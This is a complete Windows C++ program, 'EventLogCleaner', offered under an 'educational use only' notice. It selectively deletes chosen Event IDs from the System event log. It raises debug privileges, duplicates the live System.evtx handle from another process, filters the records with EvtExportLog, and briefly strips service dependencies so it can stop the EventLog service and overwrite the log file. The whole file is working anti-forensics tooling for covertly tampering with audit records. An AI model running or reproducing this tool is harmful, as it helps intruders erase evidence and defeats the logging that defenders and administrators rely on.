/*
 * EventLogCleaner - Windows System Event ID Cleaner
 *
 * Copyright (c) 2026 Daku/beimaan & CruzX
 * All rights reserved.
 *
 * This software is provided for educational and research purposes only.
 * The authors do not condone or support the use of this software for
 * malicious purposes or illegal activities.
 *
 * Permission is hereby granted, free of charge, to any person obtaining
 * a copy of this software and associated documentation files (the "Software"),
 * to deal in the Software without restriction, including without limitation
 * the rights to use, copy, modify, merge, publish, distribute, sublicense,
 * and/or sell copies of the Software, and to permit persons to whom the
 * Software is furnished to do so, subject to the following conditions:
 *
 * The above copyright notice and this permission notice shall be included
 * in all copies or substantial portions of the Software.
 *
 * THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS
 * OR IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
 * FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL
 * THE AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
 * LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING
 * FROM, OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER
 * DEALINGS IN THE SOFTWARE.
 *
 * Educational Use Only - This code demonstrates Windows event log security
 * research techniques and should only be used for legitimate security
 * research, education, and authorized testing purposes.
 */

typedef long NTSTATUS;
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <objbase.h>
#include <winsvc.h>
#include <winevt.h>
#include <iostream>
#include <string>
#include <vector>
#include <algorithm>

#pragma comment(lib, "wevtapi.lib")

#define NT_SUCCESS(x) ((x) >= 0)
#define STATUS_INFO_LENGTH_MISMATCH 0xc0000004
#define SystemHandleInformation 16
#define ObjectBasicInformation 0
#define ObjectNameInformation 1
#define ObjectTypeInformation 2

#define COLOR_DEFAULT 7
#define COLOR_SUCCESS 10
#define COLOR_ERROR 12
#define COLOR_WARNING 14
#define COLOR_INFO 11
#define COLOR_CYAN 3

static void SetColor(int color)
{
	HANDLE hConsole = GetStdHandle(STD_OUTPUT_HANDLE);
	SetConsoleTextAttribute(hConsole, color);
}

static void ResetColor()
{
	SetColor(COLOR_DEFAULT);
}

static const wchar_t* k_SystemLog =
L"C:\\Windows\\System32\\winevt\\Logs\\System.evtx";

typedef NTSTATUS(NTAPI* _NtQuerySystemInformation)(
	ULONG SystemInformationClass,
	PVOID SystemInformation,
	ULONG SystemInformationLength,
	PULONG ReturnLength
	);

typedef NTSTATUS(NTAPI* _NtDuplicateObject)(
	HANDLE SourceProcessHandle,
	HANDLE SourceHandle,
	HANDLE TargetProcessHandle,
	PHANDLE TargetHandle,
	ACCESS_MASK DesiredAccess,
	ULONG Attributes,
	ULONG Options
	);

typedef NTSTATUS(NTAPI* _NtQueryObject)(
	HANDLE ObjectHandle,
	ULONG ObjectInformationClass,
	PVOID ObjectInformation,
	ULONG ObjectInformationLength,
	PULONG ReturnLength
	);

typedef struct _UNICODE_STRING
{
	USHORT Length;
	USHORT MaximumLength;
	PWSTR Buffer;
} UNICODE_STRING, * PUNICODE_STRING;

typedef struct _SYSTEM_HANDLE
{
	ULONG ProcessId;
	BYTE ObjectTypeNumber;
	BYTE Flags;
	USHORT Handle;
	PVOID Object;
	ACCESS_MASK GrantedAccess;
} SYSTEM_HANDLE, * PSYSTEM_HANDLE;

typedef struct _SYSTEM_HANDLE_INFORMATION
{
	ULONG HandleCount;
	SYSTEM_HANDLE Handles[1];
} SYSTEM_HANDLE_INFORMATION, * PSYSTEM_HANDLE_INFORMATION;

typedef enum _POOL_TYPE
{
	NonPagedPool,
	PagedPool,
	NonPagedPoolMustSucceed,
	DontUseThisType,
	NonPagedPoolCacheAligned,
	NonPagedPoolCacheAlignedMustS
} POOL_TYPE, * PPOOL_TYPE;

typedef struct _OBJECT_TYPE_INFORMATION
{
	UNICODE_STRING Name;
	ULONG TotalNumberOfObjects;
	ULONG TotalNumberOfHandles;
	ULONG TotalPagedPoolUsage;
	ULONG TotalNonPagedPoolUsage;
	ULONG TotalNamePoolUsage;
	ULONG TotalHandleTableUsage;
	ULONG HighWaterNumberOfObjects;
	ULONG HighWaterNumberOfHandles;
	ULONG HighWaterPagedPoolUsage;
	ULONG HighWaterNonPagedPoolUsage;
	ULONG HighWaterNamePoolUsage;
	ULONG HighWaterHandleTableUsage;
	ULONG InvalidAttributes;
	GENERIC_MAPPING GenericMapping;
	ULONG ValidAccess;
	BOOLEAN SecurityRequired;
	BOOLEAN MaintainHandleCount;
	USHORT MaintainTypeList;
	POOL_TYPE PoolType;
	ULONG PagedPoolUsage;
	ULONG NonPagedPoolUsage;
} OBJECT_TYPE_INFORMATION, * POBJECT_TYPE_INFORMATION;

static bool EnableDebugPrivilege()
{
	HANDLE hToken;
	if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &hToken))
		return false;

	DWORD count = 2;
	DWORD size = sizeof(TOKEN_PRIVILEGES) + (count - 1) * sizeof(LUID_AND_ATTRIBUTES);
	std::vector<BYTE> buf(size, 0);
	PTOKEN_PRIVILEGES tp = (PTOKEN_PRIVILEGES)buf.data();
	tp->PrivilegeCount = count;
	tp->Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	LookupPrivilegeValueW(nullptr, L"SeDebugPrivilege", &tp->Privileges[0].Luid);
	tp->Privileges[1].Attributes = SE_PRIVILEGE_ENABLED;
	LookupPrivilegeValueW(nullptr, L"SeSecurityPrivilege", &tp->Privileges[1].Luid);
	bool ok = AdjustTokenPrivileges(hToken, FALSE, tp, size, nullptr, nullptr) != 0;
	CloseHandle(hToken);
	return ok;
}

struct BlockCheckParam { HANDLE hEvent; HANDLE hObject; };

static DWORD WINAPI BlockCheckThread(LPVOID lpParam)
{
	BlockCheckParam* p = (BlockCheckParam*)lpParam;
	_NtQueryObject pNtQ = (_NtQueryObject)GetProcAddress(GetModuleHandleA("NtDll.dll"), "NtQueryObject");
	if (pNtQ)
	{
		PVOID buf = malloc(0x1000);
		if (buf)
		{
			ULONG retLen = 0;
			pNtQ(p->hObject, ObjectNameInformation, buf, 0x1000, &retLen);
			free(buf);
		}
	}
	SetEvent(p->hEvent);
	return 0;
}

static BOOL IsBlockingHandle(HANDLE handle)
{
	HANDLE hEvent = CreateEventW(NULL, TRUE, FALSE, NULL);
	if (!hEvent) return FALSE;

	ResetEvent(hEvent);

	BlockCheckParam param;
	param.hEvent = hEvent;
	param.hObject = handle;

	HANDLE hThread = CreateThread(NULL, 0, BlockCheckThread, &param, 0, NULL);
	if (!hThread)
	{
		CloseHandle(hEvent);
		return FALSE;
	}

	DWORD waitResult = WaitForSingleObject(hEvent, 150);
	CloseHandle(hThread);
	CloseHandle(hEvent);
	return (waitResult == WAIT_TIMEOUT);
}

static HANDLE GetEvtxFileHandle(const wchar_t* logPath)
{
	NTSTATUS status;
	PSYSTEM_HANDLE_INFORMATION handleInfo;
	ULONG handleInfoSize = 0x10000;
	HANDLE processHandle = NULL;
	ULONG i;
	DWORD ErrorPID = 0;
	SYSTEM_HANDLE handle = { 0 };
	HANDLE dupHandle = NULL;
	HANDLE resultHandle = NULL;

	wchar_t buf1[260];
	const wchar_t* filenamePtr = wcsrchr(logPath, L'\\');
	if (filenamePtr) filenamePtr++;
	else filenamePtr = logPath;
	swprintf_s(buf1, 260, L"%s", filenamePtr);
	_wcslwr_s(buf1, wcslen(buf1) + 1);

	_NtQuerySystemInformation NtQuerySystemInformation = (_NtQuerySystemInformation)GetProcAddress(GetModuleHandleA("NtDll.dll"), "NtQuerySystemInformation");
	if (!NtQuerySystemInformation) return NULL;

	_NtDuplicateObject NtDuplicateObject = (_NtDuplicateObject)GetProcAddress(GetModuleHandleA("NtDll.dll"), "NtDuplicateObject");
	if (!NtDuplicateObject) return NULL;

	_NtQueryObject NtQueryObject = (_NtQueryObject)GetProcAddress(GetModuleHandleA("NtDll.dll"), "NtQueryObject");
	if (!NtQueryObject) return NULL;

	handleInfo = (PSYSTEM_HANDLE_INFORMATION)malloc(handleInfoSize);
	while ((status = NtQuerySystemInformation(SystemHandleInformation, handleInfo, handleInfoSize, NULL)) == STATUS_INFO_LENGTH_MISMATCH)
		handleInfo = (PSYSTEM_HANDLE_INFORMATION)realloc(handleInfo, handleInfoSize *= 2);

	if (!NT_SUCCESS(status)) { free(handleInfo); return NULL; }

	UNICODE_STRING objectName;
	ULONG returnLength;

	for (i = 0; i < handleInfo->HandleCount; i++)
	{
		handle = handleInfo->Handles[i];
		dupHandle = NULL;
		POBJECT_TYPE_INFORMATION objectTypeInfo = NULL;
		PVOID objectNameInfo = NULL;

		if (handle.ProcessId == ErrorPID) continue;

		if (!(processHandle = OpenProcess(PROCESS_DUP_HANDLE, FALSE, handle.ProcessId)))
		{
			ErrorPID = handle.ProcessId;
			continue;
		}

		if (!NT_SUCCESS(NtDuplicateObject(processHandle, (HANDLE)handle.Handle, GetCurrentProcess(), &dupHandle, 0, 0, 0)))
		{
			CloseHandle(processHandle);
			continue;
		}

		objectTypeInfo = (POBJECT_TYPE_INFORMATION)malloc(0x1000);
		if (!objectTypeInfo)
		{
			CloseHandle(dupHandle);
			CloseHandle(processHandle);
			continue;
		}
		if (!NT_SUCCESS(NtQueryObject(dupHandle, ObjectTypeInformation, objectTypeInfo, 0x1000, NULL)))
		{
			free(objectTypeInfo);
			CloseHandle(dupHandle);
			CloseHandle(processHandle);
			continue;
		}

		if (objectTypeInfo->Name.Buffer && wcslen(objectTypeInfo->Name.Buffer) > 0)
		{
			if (_wcsicmp(objectTypeInfo->Name.Buffer, L"File") != 0)
			{
				free(objectTypeInfo);
				CloseHandle(dupHandle);
				CloseHandle(processHandle);
				continue;
			}
		}

		objectNameInfo = malloc(0x1000);
		if (!objectNameInfo)
		{
			free(objectTypeInfo);
			CloseHandle(dupHandle);
			CloseHandle(processHandle);
			continue;
		}

		if (IsBlockingHandle(dupHandle) == TRUE)
		{
			free(objectTypeInfo);
			free(objectNameInfo);
			CloseHandle(dupHandle);
			CloseHandle(processHandle);
			continue;
		}

		if (!NT_SUCCESS(NtQueryObject(dupHandle, ObjectNameInformation, objectNameInfo, 0x1000, &returnLength)))
		{
			objectNameInfo = realloc(objectNameInfo, returnLength);
			if (!NT_SUCCESS(NtQueryObject(dupHandle, ObjectNameInformation, objectNameInfo, returnLength, NULL)))
			{
				free(objectTypeInfo);
				free(objectNameInfo);
				CloseHandle(dupHandle);
				CloseHandle(processHandle);
				continue;
			}
		}

		objectName = *(PUNICODE_STRING)objectNameInfo;
		if (objectName.Length && objectName.Buffer)
		{
			_wcslwr_s(objectName.Buffer, wcslen(objectName.Buffer) + 1);
			if (wcsstr(objectName.Buffer, buf1) != 0)
			{
				HANDLE newHandle = NULL;
				if (DuplicateHandle(processHandle, (HANDLE)handle.Handle, GetCurrentProcess(), &newHandle, 0, 0, DUPLICATE_SAME_ACCESS))
				{
					resultHandle = newHandle;
					free(objectTypeInfo);
					free(objectNameInfo);
					CloseHandle(dupHandle);
					CloseHandle(processHandle);
					free(handleInfo);
					return resultHandle;
				}
			}
		}

		free(objectTypeInfo);
		free(objectNameInfo);
		CloseHandle(dupHandle);
		CloseHandle(processHandle);
	}

	free(handleInfo);
	return NULL;
}

struct DepEntry { std::wstring name; std::vector<WCHAR> origDeps; };

static std::vector<DepEntry> StopEventLogService(SC_HANDLE scm)
{
	std::vector<DepEntry> changedDeps;
	SC_HANDLE hSvc = OpenServiceW(scm, L"EventLog", SERVICE_ENUMERATE_DEPENDENTS);
	if (!hSvc) return changedDeps;

	DWORD bytesNeeded = 0, count = 0;
	EnumDependentServicesW(hSvc, SERVICE_ACTIVE, nullptr, 0, &bytesNeeded, &count);
	if (GetLastError() == ERROR_MORE_DATA && bytesNeeded > 0)
	{
		std::vector<BYTE> buf(bytesNeeded);
		LPENUM_SERVICE_STATUSW deps = (LPENUM_SERVICE_STATUSW)buf.data();
		if (EnumDependentServicesW(hSvc, SERVICE_ACTIVE, deps, bytesNeeded, &bytesNeeded, &count))
		{
			for (DWORD i = 0; i < count; i++)
			{
				SC_HANDLE hDep = OpenServiceW(scm, deps[i].lpServiceName,
					SERVICE_QUERY_CONFIG | SERVICE_CHANGE_CONFIG);
				if (!hDep) continue;

				DWORD cfgBytes = 0;
				QueryServiceConfigW(hDep, nullptr, 0, &cfgBytes);
				if (GetLastError() != ERROR_INSUFFICIENT_BUFFER) { CloseServiceHandle(hDep); continue; }

				std::vector<BYTE> cfgBuf(cfgBytes);
				LPQUERY_SERVICE_CONFIGW pCfg = (LPQUERY_SERVICE_CONFIGW)cfgBuf.data();
				if (!QueryServiceConfigW(hDep, pCfg, cfgBytes, &cfgBytes)) { CloseServiceHandle(hDep); continue; }

				if (!pCfg->lpDependencies || !pCfg->lpDependencies[0]) { CloseServiceHandle(hDep); continue; }

				bool hasEventLog = false;
				WCHAR* p = pCfg->lpDependencies;
				while (*p) { if (_wcsicmp(p, L"EventLog") == 0) { hasEventLog = true; break; } p += wcslen(p) + 1; }
				if (!hasEventLog) { CloseServiceHandle(hDep); continue; }

				DepEntry de;
				de.name = deps[i].lpServiceName;
				size_t totalLen = 0;
				p = pCfg->lpDependencies;
				while (*p) { totalLen += wcslen(p) + 1; p += wcslen(p) + 1; }
				totalLen += 1;
				de.origDeps.assign(pCfg->lpDependencies, pCfg->lpDependencies + totalLen);

				std::vector<WCHAR> newDeps;
				p = pCfg->lpDependencies;
				while (*p)
				{
					if (_wcsicmp(p, L"EventLog") != 0)
					{
						size_t len = wcslen(p) + 1;
						size_t old = newDeps.size();
						newDeps.resize(old + len);
						wcscpy_s(newDeps.data() + old, len, p);
					}
					p += wcslen(p) + 1;
				}
				newDeps.push_back(L'\0');

				if (ChangeServiceConfigW(hDep, SERVICE_NO_CHANGE, SERVICE_NO_CHANGE,
					SERVICE_NO_CHANGE, nullptr, nullptr, nullptr, newDeps.data(),
					nullptr, nullptr, nullptr))
					changedDeps.push_back(std::move(de));
				CloseServiceHandle(hDep);
			}
		}
	}
	CloseServiceHandle(hSvc);

	hSvc = OpenServiceW(scm, L"EventLog", SERVICE_STOP | SERVICE_QUERY_STATUS);
	if (hSvc)
	{
		SERVICE_STATUS ss;
		ControlService(hSvc, SERVICE_CONTROL_STOP, &ss);
		for (int tries = 0; tries < 30; tries++)
		{
			if (!QueryServiceStatus(hSvc, &ss)) break;
			if (ss.dwCurrentState == SERVICE_STOPPED) break;
			Sleep(500);
		}
		CloseServiceHandle(hSvc);
	}
	return changedDeps;
}

static void StartEventLogService(SC_HANDLE scm, std::vector<DepEntry>& changedDeps)
{
	SC_HANDLE hSvc = OpenServiceW(scm, L"EventLog", SERVICE_START | SERVICE_QUERY_STATUS);
	if (hSvc)
	{
		StartServiceW(hSvc, 0, nullptr);
		SERVICE_STATUS ss;
		for (int tries = 0; tries < 30; tries++)
		{
			if (!QueryServiceStatus(hSvc, &ss)) break;
			if (ss.dwCurrentState == SERVICE_RUNNING) break;
			Sleep(1000);
		}
		CloseServiceHandle(hSvc);
	}

	for (auto& de : changedDeps)
	{
		SC_HANDLE hDep = OpenServiceW(scm, de.name.c_str(), SERVICE_CHANGE_CONFIG);
		if (hDep)
		{
			ChangeServiceConfigW(hDep, SERVICE_NO_CHANGE, SERVICE_NO_CHANGE,
				SERVICE_NO_CHANGE, nullptr, nullptr, nullptr, de.origDeps.data(),
				nullptr, nullptr, nullptr);
			CloseServiceHandle(hDep);
		}
	}
}

static bool WriteEvtxDirect(const wchar_t* logPath, const std::vector<uint8_t>& data)
{
	SC_HANDLE scm = OpenSCManager(nullptr, nullptr, SC_MANAGER_CONNECT);
	if (!scm) return false;

	auto changedDeps = StopEventLogService(scm);

	HANDLE hOrig = INVALID_HANDLE_VALUE;
	for (int attempt = 0; attempt < 10; attempt++)
	{
		hOrig = CreateFileW(logPath, GENERIC_WRITE, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
		if (hOrig != INVALID_HANDLE_VALUE) break;
		Sleep(500);
	}
	if (hOrig == INVALID_HANDLE_VALUE)
	{
		StartEventLogService(scm, changedDeps);
		CloseServiceHandle(scm);
		return false;
	}

	DWORD written = 0;
	WriteFile(hOrig, data.data(), (DWORD)data.size(), &written, nullptr);
	SetEndOfFile(hOrig);
	CloseHandle(hOrig);

	StartEventLogService(scm, changedDeps);
	CloseServiceHandle(scm);
	return true;
}

static bool CleanSystemEventID(DWORD eventIdToRemove, bool silent)
{
	if (!silent)
	{
		SetColor(COLOR_INFO);
		std::wcout << L"[*] Clearing Event ID " << eventIdToRemove << L" from System log ... ";
		std::wcout.flush();
		ResetColor();
	}

	HANDLE hLive = GetEvtxFileHandle(k_SystemLog);
	if (!hLive)
	{
		SetColor(COLOR_ERROR);
		std::wcout << L"\n[-] Could not get System.evtx handle. Try running as Admin.\n";
		ResetColor();
		return false;
	}
	LARGE_INTEGER fileSize;
	GetFileSizeEx(hLive, &fileSize);
	if (fileSize.QuadPart < 0x2000) { CloseHandle(hLive); return false; }
	std::vector<uint8_t> fileData((size_t)fileSize.QuadPart);
	HANDLE hMapFile = CreateFileMapping(hLive, NULL, PAGE_READONLY, 0, 0, NULL);
	if (!hMapFile) { CloseHandle(hLive); return false; }
	PVOID pView = MapViewOfFile(hMapFile, FILE_MAP_READ, 0, 0, 0);
	if (!pView) { CloseHandle(hMapFile); CloseHandle(hLive); return false; }
	memcpy(fileData.data(), pView, (size_t)fileSize.QuadPart);
	UnmapViewOfFile(pView); CloseHandle(hMapFile); CloseHandle(hLive);
	if (memcmp(fileData.data(), "ElfFile", 8)) return false;

	WCHAR tmpDir[MAX_PATH]; GetTempPathW(MAX_PATH, tmpDir);
	GUID guid; CoCreateGuid(&guid); WCHAR gs[40];
	StringFromGUID2(guid, gs, 40);
	std::wstring snapPath(tmpDir);
	snapPath += (gs + 1); snapPath.pop_back(); snapPath += L".tmp";
	HANDLE hSnap = CreateFileW(snapPath.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
	if (hSnap == INVALID_HANDLE_VALUE) return false;
	DWORD written = 0;
	WriteFile(hSnap, fileData.data(), (DWORD)fileData.size(), &written, nullptr);
	CloseHandle(hSnap);

	GUID guid2; CoCreateGuid(&guid2); WCHAR gs2[40];
	StringFromGUID2(guid2, gs2, 40);
	std::wstring outPath(tmpDir);
	outPath += (gs2 + 1); outPath.pop_back(); outPath += L".tmp";

	std::wstring xpath = L"*[System[EventID != " + std::to_wstring(eventIdToRemove) + L"]]";
	if (!EvtExportLog(nullptr, snapPath.c_str(), xpath.c_str(), outPath.c_str(),
		EvtExportLogFilePath | EvtExportLogTolerateQueryErrors))
	{
		DeleteFileW(snapPath.c_str()); DeleteFileW(outPath.c_str());
		if (!silent)
		{
			SetColor(COLOR_ERROR);
			std::wcout << L"FAILED\n";
			ResetColor();
		}
		return false;
	}
	DeleteFileW(snapPath.c_str());

	HANDLE hOut = CreateFileW(outPath.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
	if (hOut == INVALID_HANDLE_VALUE) { DeleteFileW(outPath.c_str()); return false; }
	LARGE_INTEGER outSize;
	GetFileSizeEx(hOut, &outSize);
	std::vector<uint8_t> resultData((size_t)outSize.QuadPart);
	DWORD bytesRead = 0;
	ReadFile(hOut, resultData.data(), (DWORD)resultData.size(), &bytesRead, nullptr);
	CloseHandle(hOut);
	DeleteFileW(outPath.c_str());

	if (!WriteEvtxDirect(k_SystemLog, resultData))
	{
		SetColor(COLOR_WARNING);
		std::wcout << L"[!] Direct write failed\n";
		ResetColor();
		return false;
	}

	if (!silent)
	{
		SetColor(COLOR_SUCCESS);
		std::wcout << L"Done.\n";
		ResetColor();
	}
	return true;
}

static std::vector<DWORD> ParseEventIds(const std::wstring& line)
{
	std::vector<DWORD> ids;
	std::wstring cur;
	for (wchar_t c : line)
	{
		if (c >= L'0' && c <= L'9')
			cur += c;
		else if (!cur.empty())
		{
			ids.push_back(static_cast<DWORD>(_wtoi(cur.c_str())));
			cur.clear();
		}
	}
	if (!cur.empty())
		ids.push_back(static_cast<DWORD>(_wtoi(cur.c_str())));

	for (auto it = ids.begin(); it != ids.end(); )
	{
		if (*it == 0) it = ids.erase(it);
		else ++it;
	}
	return ids;
}

int wmain()
{
	CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);

	SetColor(COLOR_CYAN);
	std::wcout << L"[+] System Log Event Cleaner\n";
	ResetColor();

	if (!EnableDebugPrivilege())
	{
		SetColor(COLOR_ERROR);
		std::wcout << L"[-] Failed to enable debug privilege. Run as Administrator!\n";
		ResetColor();
		std::wcout << L"\nPress Enter to exit...";
		std::wcin.get();
		return 1;
	}

	SetColor(COLOR_SUCCESS);
	std::wcout << L"[+] Privileges enabled \n";
	ResetColor();

	while (true)
	{
		std::wcout << L"\n";
		SetColor(COLOR_INFO);
		std::wcout << L"[+] Enter System Event ID(s) to clear (space/comma separated), or 0 to exit: ";
		ResetColor();

		std::wstring inputLine;
		std::getline(std::wcin, inputLine);

		std::vector<DWORD> ids = ParseEventIds(inputLine);
		if (ids.empty())
		{
			std::wcout << L"\n";
			break;
		}

		for (DWORD id : ids)
		{
			if (CleanSystemEventID(id, false))
				SetColor(COLOR_SUCCESS);
			else
				SetColor(COLOR_ERROR);

			std::wcout << L"\n";
			ResetColor();
		}

		SetColor(COLOR_INFO);
		std::wcout << L"[+] Done. Enter another ID or 0 to exit.\n";
		ResetColor();
	}

	std::wcout << L"\nPress Enter to exit...";
	std::wcin.get();
	return 0;
}